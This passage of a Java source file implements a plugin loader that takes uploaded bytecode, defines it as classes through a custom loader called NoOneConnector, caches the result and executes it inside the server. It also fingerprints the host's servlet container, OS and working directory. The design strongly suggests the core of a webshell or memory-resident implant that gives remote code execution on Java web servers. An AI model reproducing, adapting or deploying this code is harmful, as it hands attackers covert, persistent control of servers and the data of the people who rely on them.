                mounts.add(mount);
            }
        }
        data.put("mounts", mounts);
        Map response = successResp();
        response.put("data", data);
        return response;
    }

    private Map runtimeInfo() {
        Map data = new LinkedHashMap();
        data.put("language", "java");
        data.put("version", System.getProperty("java.version", "1.5"));
        String container = "JVM";
        if (System.getProperty("catalina.base", "").length() > 0) container = "Apache Tomcat";
        else {
            String[] names = new String[]{"org.springframework.web.server.WebFilter", "org.springframework.web.servlet.DispatcherServlet", "javax.servlet.Servlet", "jakarta.servlet.Servlet"};
            String[] labels = new String[]{"Spring WebFlux", "Spring MVC", "Servlet", "Servlet"};
            for (int i = 0; i < names.length; i++) {
                try { Class.forName(names[i]); container = labels[i]; break; } catch (Throwable ignored) {}
            }
        }
        data.put("container", container);
        data.put("os", System.getProperty("os.name", "unknown"));
        data.put("arch", System.getProperty("os.arch", "unknown"));
        data.put("work_dir", System.getProperty("user.dir", ""));
        data.put("path_sep", File.separator);
        data.put("reactive", Boolean.valueOf((runtimeFlags & 1) != 0));
        return data;
    }

    private Map handlePluginCache(Map req) {
        String op = stringValue(req.get("op"));
        if ("plugin_list".equals(op)) {
            List ids = new ArrayList();
            List details = new ArrayList();
            int totalBytes;
            synchronized (pluginCache) {
                totalBytes = cacheBytes;
                for (Iterator it = pluginCache.values().iterator(); it.hasNext();) {
                    Object[] entry = (Object[]) it.next();
                    ids.add(entry[0] + "@" + entry[1]);
                    Map item = new LinkedHashMap();
                    item.put("plugin_id", entry[0]);
                    item.put("plugin_ver", entry[1]);
                    item.put("size", entry[5]);
                    item.put("hits", new Long(((long[]) entry[6])[0]));
                    item.put("sha256", hexEncode((byte[]) entry[2]));
                    details.add(item);
                }
            }
            Map response = successResp();
            response.put("runtime", "java " + System.getProperty("java.version", "1.5"));
            response.put("cache_mode", "collectible_loader");
            response.put("cache_count", new Integer(details.size()));
            response.put("cache_cap", new Integer(16));
            response.put("cache_bytes", new Integer(totalBytes));
            response.put("cache_max_bytes", new Integer(2097152));
            response.put("max_payload_bytes", new Integer(262144));
            response.put("plugins", ids);
            response.put("plugin_details", details);
            return response;
        }
        if ("plugin_unload".equals(op)) {
            String id = stringValue(req.get("plugin_id"));
            if (!"*".equals(id) && !validName(id, 64, false)) return errorResp("invalid_plugin_id", null);
            int count = 0;
            synchronized (pluginCache) {
                if ("*".equals(id)) {
                    count = pluginCache.size();
                    for (Iterator it = pluginCache.values().iterator(); it.hasNext();) closePlugin(((Object[]) it.next())[3]);
                    pluginCache.clear();
                    cacheBytes = 0;
                } else {
                    Object[] entry = (Object[]) pluginCache.remove(id);
                    if (entry != null) {
                        count = 1;
                        cacheBytes -= ((Integer) entry[5]).intValue();
                        closePlugin(entry[3]);
                    }
                }
            }
            Map response = successResp();
            response.put("unloaded", new Integer(count));
            return response;
        }
        String id = stringValue(req.get("plugin_id"));
        String ver = stringValue(req.get("plugin_ver"));
        byte[] payload = bytesValue(req.get("payload"));
        Map invalid = validatePlugin(id, ver, payload, req);
        if (invalid != null) return invalid;
        byte[] digest = sha256(payload);
        synchronized (pluginCache) {
            Object[] existing = (Object[]) pluginCache.get(id);
            if (existing != null && ver.equals(existing[1]) && constantTimeEquals((byte[]) existing[2], digest)) {
                pluginCache.remove(id);
                pluginCache.put(id, existing);
                Map response = successResp();
                response.put("plugin_id", id);
                response.put("plugin_ver", ver);
                response.put("already_loaded", "1");
                return response;
            }
        }
        Object[] loaded;
        try {
            loaded = loadPlugin(id, ver, payload);
        } catch (Throwable t) {
            return errorResp("load_failed", t.toString());
        }
        synchronized (pluginCache) { putCacheEntry(id, loaded); }
        Map response = successResp();
        response.put("plugin_id", id);
        response.put("plugin_ver", ver);
        response.put("already_loaded", "0");
        return response;
    }

    private Map handlePluginExec(Map req) {
        String id = stringValue(req.get("plugin_id"));
        String ver = stringValue(req.get("plugin_ver"));
        byte[] payload = bytesValue(req.get("payload"));
        byte[] expectedSha = bytesValue(req.get("sha256"));
        Object cacheValue = req.get("cache");
        boolean cache = !req.containsKey("cache");
        if (cacheValue instanceof Boolean) cache = ((Boolean) cacheValue).booleanValue();
        else if (req.containsKey("cache")) {
            String text = stringValue(cacheValue);
            cache = "1".equals(text) || "true".equalsIgnoreCase(text);
        }
        boolean hasPayload = payload != null && payload.length > 0;
        Object[] entry = null;
        boolean ephemeral = hasPayload && !cache;
        if (!ephemeral) {
            synchronized (pluginCache) {
                entry = (Object[]) pluginCache.remove(id);
                if (entry != null) pluginCache.put(id, entry);
            }
        }
        if (entry != null) {
            byte[] wantSha = hasPayload ? sha256(payload) : (expectedSha != null && expectedSha.length == 32 ? expectedSha : null);
            if ((wantSha != null && !constantTimeEquals((byte[]) entry[2], wantSha)) || (hasPayload && ver.length() > 0 && !ver.equals(entry[1]))) {
                if (hasPayload) entry = null;
                else return errorResp("plugin_version_mismatch", "cached digest differs");
            }
        }
        if (entry == null && hasPayload) {
            Map invalid = validatePlugin(id, ver, payload, req);
            if (invalid != null) return invalid;
            try {
                entry = loadPlugin(id, ver, payload);
            } catch (Throwable t) {
                return errorResp("load_failed", t.toString());
            }
            if (cache) {
                synchronized (pluginCache) { putCacheEntry(id, entry); }
            }
        }
        if (entry == null) return errorResp("plugin_not_staged", "plugin not cached: " + id);
        if (ver.length() > 0 && !ver.equals(entry[1])) {
            if (ephemeral) closePlugin(entry[3]);
            return errorResp("plugin_version_mismatch", "cached version differs");
        }
        Map out = new LinkedHashMap();
        long started = System.currentTimeMillis();
        boolean ok;
        try {
            Map args = req.get("args") instanceof Map ? (Map) req.get("args") : new LinkedHashMap();
            Hashtable legacyOut = new Hashtable();
            try {
                ok = entry[3].equals(new Object[]{"exec", args, out});
            } catch (ClassCastException e) {
                ok = false;
            }
            if (!ok) {
                Hashtable legacyIn = new Hashtable();
                for (Iterator it = args.entrySet().iterator(); it.hasNext();) {
                    Map.Entry arg = (Map.Entry) it.next();
                    Object value = arg.getValue();
                    if (value instanceof Map) legacyIn.put(arg.getKey(), encodeNTLV((Map) value));
                    else if (value instanceof List) legacyIn.put(arg.getKey(), utf8Bytes(allowedRootsValue(value)));
                    else if (value instanceof Boolean) legacyIn.put(arg.getKey(), utf8Bytes(((Boolean) value).booleanValue() ? "1" : "0"));
                    else if (value == null) legacyIn.put(arg.getKey(), new byte[0]);
                    else if (value instanceof byte[]) legacyIn.put(arg.getKey(), value);
                    else legacyIn.put(arg.getKey(), utf8Bytes(String.valueOf(value)));
                }
                ok = entry[3].equals(new Object[]{"exec", legacyIn, legacyOut});
                for (Iterator it = legacyOut.entrySet().iterator(); it.hasNext();) {
                    Map.Entry item = (Map.Entry) it.next();
                    out.put(String.valueOf(item.getKey()), item.getValue());
                }
            }
        } catch (Throwable t) {
            return errorResp("exec_failed", t.toString());
        } finally {
            if (ephemeral) closePlugin(entry[3]);
        }
        if (!ok) return errorResp("abi_mismatch", "plugin exec ABI rejected request");
        if (!ephemeral) {
            synchronized (pluginCache) { ((long[]) entry[6])[0]++; }
        }
        Map response = successResp();
        response.put("data", out);
        response.put("plugin_id", id);
        response.put("plugin_ver", entry[1]);
        response.put("duration_ms", new Long(System.currentTimeMillis() - started));
        response.put("cache_hit", Boolean.valueOf(!ephemeral));
        return response;
    }

    private Map validatePlugin(String id, String ver, byte[] payload, Map req) {
        if (!validName(id, 64, false)) return errorResp("invalid_plugin_id", null);
        if (!validName(ver, 32, true)) return errorResp("invalid_plugin_ver", null);
        if (payload == null || payload.length == 0) return errorResp("invalid_payload", "missing payload");
        if (payload.length > 262144) return errorResp("payload_too_large", null);
        byte[] expected = bytesValue(req.get("sha256"));
        if (expected != null && !constantTimeEquals(expected, sha256(payload))) return errorResp("digest_mismatch", null);
        return null;
    }

    private Object[] loadPlugin(String id, String ver, byte[] payload) throws Exception {
        if (installedCollector != null && "diag.sys_info".equals(id)) {
            return new Object[]{id, ver, sha256(payload), installedCollector, null, new Integer(payload.length), new long[1]};
        }
        ClassLoader parent = getClass().getClassLoader();
        if (parent == null) parent = Thread.currentThread().getContextClassLoader();
        NoOneConnector loader = new NoOneConnector(parent);
        return new Object[]{id, ver, sha256(payload), loader.definePluginClass(payload).newInstance(), loader, new Integer(payload.length), new long[1]};
    }

    private void putCacheEntry(String id, Object[] entry) {
        Object[] old = (Object[]) pluginCache.remove(id);
        if (old != null) {
            cacheBytes -= ((Integer) old[5]).intValue();
            closePlugin(old[3]);
        }
        while (!pluginCache.isEmpty() && (pluginCache.size() >= 16 || cacheBytes + ((Integer) entry[5]).intValue() > 2097152)) {
            Iterator it = pluginCache.entrySet().iterator();
            Map.Entry oldest = (Map.Entry) it.next();
            it.remove();
            Object[] evicted = (Object[]) oldest.getValue();
            cacheBytes -= ((Integer) evicted[5]).intValue();
            closePlugin(evicted[3]);
        }
        pluginCache.put(id, entry);
        cacheBytes += ((Integer) entry[5]).intValue();
    }

    private List cachedPluginList() {
        List list = new ArrayList();
        synchronized (pluginCache) {
            for (Iterator it = pluginCache.values().iterator(); it.hasNext();) {
                Object[] entry = (Object[]) it.next();
                list.add(entry[0] + "@" + entry[1]);
            }
        }
        return list;
    }

    private static void closePlugin(Object plugin) {
        try { plugin.equals(new Object[]{"close"}); } catch (Throwable ignored) {}
    }

    private Map successResp() {
        Map out = new LinkedHashMap();
        out.put("status", "ok");
        out.put("runtime", "java " + System.getProperty("java.version", "1.5"));
        out.put("boot_instance_id", utf8String(bootInstanceId));
        return out;
    }

    private static Map errorResp(String code, String detail) {
        Map out = new LinkedHashMap();
        out.put("status", "error");
        out.put("error_code", code);
        out.put("error", code);
        if (detail != null && detail.length() > 0) {
            if (detail.length() > 512) detail = detail.substring(0, 512);
            out.put("error_detail", detail);
        }
        return out;
    }

    private static boolean validName(String value, int max, boolean version) {
        if (value.length() < 1 || value.length() > max) return false;
        for (int i = 0; i < value.length(); i++) {
            char c = value.charAt(i);
            if (!(c >= 'A' && c <= 'Z') && !(c >= 'a' && c <= 'z') && !(c >= '0' && c <= '9') && c != '.' && c != '_' && c != '-' && !(version && c == '+')) return false;
        }
        return true;
    }

    public static byte[] encodeNTLV(Map map) {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        int[] elements = new int[]{0};
        if (!writeValue(out, map, 0, elements)) throw new IllegalArgumentException("unsupported NTLV value");
        return out.toByteArray();
    }

    public static Map decodeMap(byte[] data) {
        if (data == null || data.length == 0 || data[0] != 7) return null;
        int[] offset = new int[]{0};
        int[] elements = new int[]{0};
        Object value = readValue(data, offset, 0, elements);
        if (!(value instanceof Map) || offset[0] != data.length) return null;
        return (Map) value;
    }

    private static boolean writeValue(ByteArrayOutputStream out, Object value, int depth, int[] elements) {
        if (depth > 16 || ++elements[0] > 16384) return false;
        if (value == null) { out.write(0); return true; }
        if (value instanceof Boolean) {
            out.write(1); out.write(((Boolean) value).booleanValue() ? 1 : 0); return true;
        }
        if (value instanceof Byte || value instanceof Short || value instanceof Integer) {
            out.write(2); writeBE32(out, ((Number) value).intValue()); return true;
        }
        if (value instanceof Long || value instanceof java.math.BigInteger) {
            out.write(3);
            long number = ((Number) value).longValue();
            writeBE32(out, (int) (number >>> 32));
            writeBE32(out, (int) number);
            return true;
        }
        if (value instanceof String) {
            byte[] bytes = utf8Bytes((String) value);
            out.write(4); writeBE32(out, bytes.length); out.write(bytes, 0, bytes.length); return true;
        }
        if (value instanceof byte[]) {
            byte[] bytes = (byte[]) value;
            out.write(5); writeBE32(out, bytes.length); out.write(bytes, 0, bytes.length); return true;
        }
        if (value instanceof List || value instanceof Object[]) {
            List list = value instanceof List ? (List) value : Arrays.asList((Object[]) value);
            out.write(6); writeBE32(out, list.size());
            for (int i = 0; i < list.size(); i++) if (!writeValue(out, list.get(i), depth + 1, elements)) return false;
            return true;
        }
        if (value instanceof Map) {
            Map map = (Map) value;
            List keys = new ArrayList(map.keySet());
            for (int i = 0; i < keys.size(); i++) if (!(keys.get(i) instanceof String)) return false;
            for (int i = 1; i < keys.size(); i++) {
                String key = (String) keys.get(i);
                byte[] encoded = utf8Bytes(key);
                int j = i - 1;
                while (j >= 0) {
                    byte[] previous = utf8Bytes((String) keys.get(j));
                    int n = Math.min(previous.length, encoded.length);
                    int diff = 0;
                    for (int k = 0; k < n; k++) {
                        diff = (previous[k] & 255) - (encoded[k] & 255);
                        if (diff != 0) break;
                    }
                    if (diff == 0) diff = previous.length - encoded.length;
                    if (diff <= 0) break;
                    keys.set(j + 1, keys.get(j));
                    j--;
                }
                keys.set(j + 1, key);
            }
            out.write(7); writeBE32(out, keys.size());
            for (int i = 0; i < keys.size(); i++) {
                byte[] key = utf8Bytes((String) keys.get(i));
                if (key.length > 65535) return false;
                out.write((key.length >>> 8) & 255); out.write(key.length & 255);
                out.write(key, 0, key.length);
                if (!writeValue(out, map.get(keys.get(i)), depth + 1, elements)) return false;
            }
            return true;
        }
        return false;
    }

    private static Object readValue(byte[] data, int[] offset, int depth, int[] elements) {
        if (depth > 16 || ++elements[0] > 16384 || offset[0] >= data.length) return INVALID_NTLV;
        int tag = data[offset[0]++] & 255;
        if (tag == 0) return null;
        if (tag == 1) {
            if (offset[0] >= data.length) return INVALID_NTLV;
            int b = data[offset[0]++] & 255;
            return b <= 1 ? (Object) Boolean.valueOf(b == 1) : INVALID_NTLV;
        }
        if (tag == 2) {
            if (data.length - offset[0] < 4) return INVALID_NTLV;
            int value = readBE32(data, offset[0]); offset[0] += 4; return new Integer(value);
        }
        if (tag == 3) {
            if (data.length - offset[0] < 8) return INVALID_NTLV;
            long value = readBE64(data, offset[0]); offset[0] += 8; return new Long(value);
        }
        if (tag == 4 || tag == 5) {
            if (data.length - offset[0] < 4) return INVALID_NTLV;
            int len = readBE32(data, offset[0]); offset[0] += 4;
            if (len < 0 || len > data.length - offset[0]) return INVALID_NTLV;
            byte[] bytes = slice(data, offset[0], len); offset[0] += len;
            return tag == 4 ? (Object) utf8String(bytes) : (Object) bytes;
        }
        if (tag == 6 || tag == 7) {
            if (data.length - offset[0] < 4) return INVALID_NTLV;
            int count = readBE32(data, offset[0]); offset[0] += 4;
            if (count < 0 || count > data.length - offset[0] || (tag == 7 && count * 3 > data.length - offset[0])) return INVALID_NTLV;
            List list = tag == 6 ? new ArrayList(count) : null;
            Map map = tag == 7 ? new LinkedHashMap() : null;
            for (int i = 0; i < count; i++) {
                String key = null;
                if (tag == 7) {
                    if (data.length - offset[0] < 2) return INVALID_NTLV;
                    int len = ((data[offset[0]] & 255) << 8) | (data[offset[0] + 1] & 255); offset[0] += 2;
                    if (len > data.length - offset[0]) return INVALID_NTLV;
                    key = utf8String(slice(data, offset[0], len)); offset[0] += len;
                }
                int before = offset[0];
                Object value = readValue(data, offset, depth + 1, elements);
                if (before == offset[0] || value == INVALID_NTLV) return INVALID_NTLV;
                if (tag == 6) list.add(value); else map.put(key, value);
            }
            return tag == 6 ? (Object) list : (Object) map;
        }
        return INVALID_NTLV;
    }

    private static byte[] bytesValue(Object value) { return value instanceof byte[] ? (byte[]) value : null; }

    private static String stringValue(Object value) {
        return value == null ? "" : (value instanceof byte[] ? utf8String((byte[]) value) : String.valueOf(value));
    }

    private static long longValue(Object value, long fallback) {
        if (value instanceof Number) return ((Number) value).longValue();
        try { return Long.parseLong(stringValue(value)); } catch (Throwable t) { return fallback; }
    }

    private static boolean isAllowed(File file, Object allowedRoots) {
        if (allowedRoots == null) return true;
        String roots = allowedRootsValue(allowedRoots);
        if (roots.trim().length() == 0) return true;
        try {
            String path = file.getCanonicalPath();
            String[] items = roots.split("[,;\\n]");
            for (int i = 0; i < items.length; i++) {
                if (items[i].trim().length() == 0) continue;
                String root = new File(items[i].trim()).getCanonicalPath();
                String prefix = root.endsWith(File.separator) ? root : root + File.separator;
                if (path.equals(root) || path.startsWith(prefix)) return true;
            }
        } catch (Throwable ignored) {}
        return false;
    }

    private static String allowedRootsValue(Object value) {
        if (!(value instanceof List)) return stringValue(value);
        List list = (List) value;
        StringBuffer out = new StringBuffer();
        for (int i = 0; i < list.size(); i++) {
            if (i > 0) out.append('\n');
            out.append(stringValue(list.get(i)));
        }
        return out.toString();
    }

    private static byte[] slice(byte[] data, int offset, int length) {
        byte[] out = new byte[length];
        System.arraycopy(data, offset, out, 0, length);
        return out;
    }

    private static boolean constantTimeEquals(byte[] a, byte[] b) {
        return a != null && b != null && a.length == b.length && constantTimeEquals(a, 0, b, 0, b.length);
    }

    private static boolean constantTimeEquals(byte[] a, int aOff, byte[] b, int bOff, int length) {
        if (a == null || b == null || a.length - aOff < length || b.length - bOff < length) return false;
        int diff = 0;
        for (int i = 0; i < length; i++) diff |= (a[aOff + i] ^ b[bOff + i]) & 255;
        return diff == 0;
    }

    public static byte[] sha256(byte[] data) {
        try { return MessageDigest.getInstance("SHA-256").digest(data); }
        catch (NoSuchAlgorithmException e) { throw new IllegalStateException(e); }
    }

    public static byte[] hmacSha256(byte[] key, byte[] data) {
        return hmacWithSpec(new SecretKeySpec(key, "HmacSHA256"), data, 0, data.length);
    }

    private static int readBE24(byte[] b, int off) {
        return ((b[off] & 255) << 16) | ((b[off + 1] & 255) << 8) | (b[off + 2] & 255);
    }

    private static void writeBE24(byte[] b, int off, int value) {
        b[off] = (byte) (value >>> 16); b[off + 1] = (byte) (value >>> 8); b[off + 2] = (byte) value;
    }

    private static int readBE32(byte[] b, int off) {
        return ((b[off] & 255) << 24) | ((b[off + 1] & 255) << 16) | ((b[off + 2] & 255) << 8) | (b[off + 3] & 255);
    }

    private static long readBE64(byte[] b, int off) {
        return ((readBE32(b, off) & 0xffffffffL) << 32) | (readBE32(b, off + 4) & 0xffffffffL);
    }

    private static void writeBE32(byte[] b, int off, int value) {
        b[off] = (byte) (value >>> 24); b[off + 1] = (byte) (value >>> 16); b[off + 2] = (byte) (value >>> 8); b[off + 3] = (byte) value;
    }

    private static void writeBE32(ByteArrayOutputStream out, int value) {
        out.write((value >>> 24) & 255);
        out.write((value >>> 16) & 255);
        out.write((value >>> 8) & 255);
        out.write(value & 255);
    }

    private static byte[] utf8Bytes(String s) {
        try { return s.getBytes("UTF-8"); } catch (Exception e) { return s.getBytes(); }
    }

    private static String utf8String(byte[] b) {
        try { return new String(b, "UTF-8"); } catch (Exception e) { return new String(b); }
    }

    private static String hexEncode(byte[] data) {
        final char[] chars = "0123456789abcdef".toCharArray();
        char[] out = new char[data.length * 2];
        for (int i = 0; i < data.length; i++) {
            out[i * 2] = chars[(data[i] >>> 4) & 15];
            out[i * 2 + 1] = chars[data[i] & 15];
        }
        return new String(out);
    }
}
